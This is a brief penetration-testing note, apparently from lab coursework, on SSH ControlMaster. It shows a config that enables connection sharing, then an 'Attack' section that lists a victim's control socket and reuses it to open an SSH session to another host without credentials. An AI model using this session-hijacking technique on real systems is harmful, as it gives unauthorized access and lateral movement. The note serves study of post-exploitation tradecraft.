# ControlMaster

It's the feature that enables sharing of multiple SSH sessions over a single network connection

## Configuration

We could put the following configuration either in \~/.ssh/config or /etc/ssh/ssh\_config

```bash
Host *
    ControlPath ~/.ssh/controlmaster/%r@%h:%p
    ControlMaster auto
    ControlPersist 10m
```

## Attack

If we observe ControlMaster is configured, we could utilise it

```bash
# Find the ControlMaster session file
$ ls -al ~/.ssh/controlmaster/
drwxrwxr-x 2 offsec offsec 4096 May 13 13:55 .
drwx------ 3 offsec offsec 4096 May 13 13:55 ..
srw------- 1 offsec offsec 0 May 13 13:55 offsec@linuxvictim:22

# Use it
$ ssh offsec@linuxvictim
```
